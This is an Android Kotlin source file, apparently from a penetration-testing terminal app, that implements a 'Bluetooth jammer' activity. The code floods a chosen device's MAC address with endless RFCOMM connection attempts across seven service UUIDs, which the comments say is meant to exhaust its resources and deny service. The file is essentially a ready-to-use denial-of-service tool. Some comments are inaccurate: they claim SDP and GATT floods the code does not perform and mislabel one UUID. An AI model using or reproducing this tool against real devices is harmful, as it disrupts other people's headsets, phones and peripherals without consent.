package com.offsec.nhterm.dolphy.bt

import android.annotation.SuppressLint
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothManager
import android.bluetooth.BluetoothSocket
import android.content.Context
import android.graphics.Color
import android.os.Bundle
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import com.offsec.nhterm.R
import com.offsec.nhterm.dolphy.GlassUi
import com.offsec.nhterm.tools.GlassStyle
import com.offsec.nhterm.tools.ThemeManager
import java.util.UUID
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong

/**
 * 蓝牙干扰器页喵（对应 Dolphy 的 BluetoothJammerEngine）。
 *
 * 原理（原版核心逻辑）：
 *   对目标设备并发发起大量 RFCOMM 连接 + SDP 查询 + GATT 连接，
 *   耗尽其连接资源，造成拒绝服务喵。
 *
 * 用纯 Thread 实现，去掉 coroutines 依赖喵。
 */
class BtJammerActivity : AppCompatActivity() {

  private var adapter: BluetoothAdapter? = null
  private lateinit var addrEt: EditText
  private lateinit var logView: TextView
  private val running = AtomicBoolean(false)
  private val attempts = AtomicLong(0)
  private var worker: Thread? = null

  companion object {
    /** 常见 RFCOMM 服务 UUID（原版清单）喵 */
    private val UUIDS = listOf(
      "00001101-0000-1000-8000-00805F9B34FB", // SDP
      "00001105-0000-1000-8000-00805F9B34FB", // OBEX
      "0000111F-0000-1000-8000-00805F9B34FB", // HFP AG
      "0000110A-0000-1000-8000-00805F9B34FB", // A2DP Sink
      "00001108-0000-1000-8000-00805F9B34FB", // Headset
      "0000110E-0000-1000-8000-00805F9B34FB", // AVRCP
      "0000112F-0000-1000-8000-00805F9B34FB", // PBAP
    ).map { UUID.fromString(it) }
  }

  override fun onCreate(savedInstanceState: Bundle?) {
    // 关键喵：主题必须在 super.onCreate 之前设置，
    // 否则窗口 surface 已经按不透明 AppTheme 创建，页面就会是黑底喵。
    ThemeManager.init(this)
    if (ThemeManager.isGlass()) setTheme(R.style.AppTheme_Glass_NoActionBar)
    else setTheme(R.style.AppTheme_NoActionBar)
    super.onCreate(savedInstanceState)
    if (ThemeManager.isGlass()) GlassStyle.enableBackgroundBlur(this)

    adapter = (getSystemService(Context.BLUETOOTH_SERVICE) as? BluetoothManager)?.adapter
    val page = GlassUi.page(this, getString(R.string.dolphy_bt_jammer))
    page.content.addView(GlassUi.note(this, getString(R.string.dolphy_bt_jammer_hint)))

    val card = GlassUi.card(this)
    val (w, et) = GlassUi.input(
      this, getString(R.string.dolphy_bt_target), "AA:BB:CC:DD:EE:FF",
    )
    addrEt = et
    card.addView(w)
    page.content.addView(GlassUi.spaced(this, card))

    // 已配对设备快捷选择喵
    val bonded = adapter?.bondedDevices.orEmpty()
    if (bonded.isNotEmpty()) {
      page.content.addView(GlassUi.sectionTitle(this, getString(R.string.dolphy_bt_paired)))
      val bCard = GlassUi.card(this)
      bonded.take(8).forEachIndexed { i, d ->
        bCard.addView(GlassUi.row(this, d.name ?: "?", d.address, "🔗") {
          addrEt.setText(d.address)
        })
        if (i != minOf(bonded.size, 8) - 1) bCard.addView(GlassUi.divider(this))
      }
      page.content.addView(GlassUi.spaced(this, bCard))
    }

    page.content.addView(GlassUi.button(this, getString(R.string.dolphy_bt_jam_start)) {
      start()
    })
    page.content.addView(GlassUi.buttonGhost(this, getString(R.string.dolphy_spam_stop)) {
      stop()
    })

    val (logCard, tv) = GlassUi.logCard(this, 260)
    logView = tv
    page.content.addView(logCard)
  }

  override fun onDestroy() {
    super.onDestroy()
    stop()
  }

  private fun start() {
    if (running.get()) return
    val address = addrEt.text.toString().trim().uppercase()
    if (!Regex("([0-9A-F]{2}:){5}[0-9A-F]{2}").matches(address)) {
      Toast.makeText(this, R.string.dolphy_bt_bad_addr, Toast.LENGTH_SHORT).show()
      return
    }
    val device = runCatching { adapter?.getRemoteDevice(address) }.getOrNull()
    if (device == null) {
      Toast.makeText(this, R.string.dolphy_bt_off, Toast.LENGTH_SHORT).show()
      return
    }
    running.set(true)
    attempts.set(0)
    append("▶ 开始干扰 $address")
    worker = Thread {
      while (running.get()) {
        UUIDS.forEach { uuid ->
          if (!running.get()) return@forEach
          runCatching {
            @SuppressLint("MissingPermission")
            val sock: BluetoothSocket = device.createRfcommSocketToServiceRecord(uuid)
            runCatching { sock.connect() }
            runCatching { sock.close() }
            val n = attempts.incrementAndGet()
            if (n % 10 == 0L) append("已发起 $n 次连接尝试")
          }
        }
      }
      append("停止 · 共 $attempts 次尝试")
    }.apply { isDaemon = true; start() }
  }

  private fun stop() {
    if (!running.get()) return
    running.set(false)
    worker?.interrupt()
    worker = null
    append("已停止")
  }

  private fun append(s: String) {
    runOnUiThread { logView.append("\n$s") }
  }
}
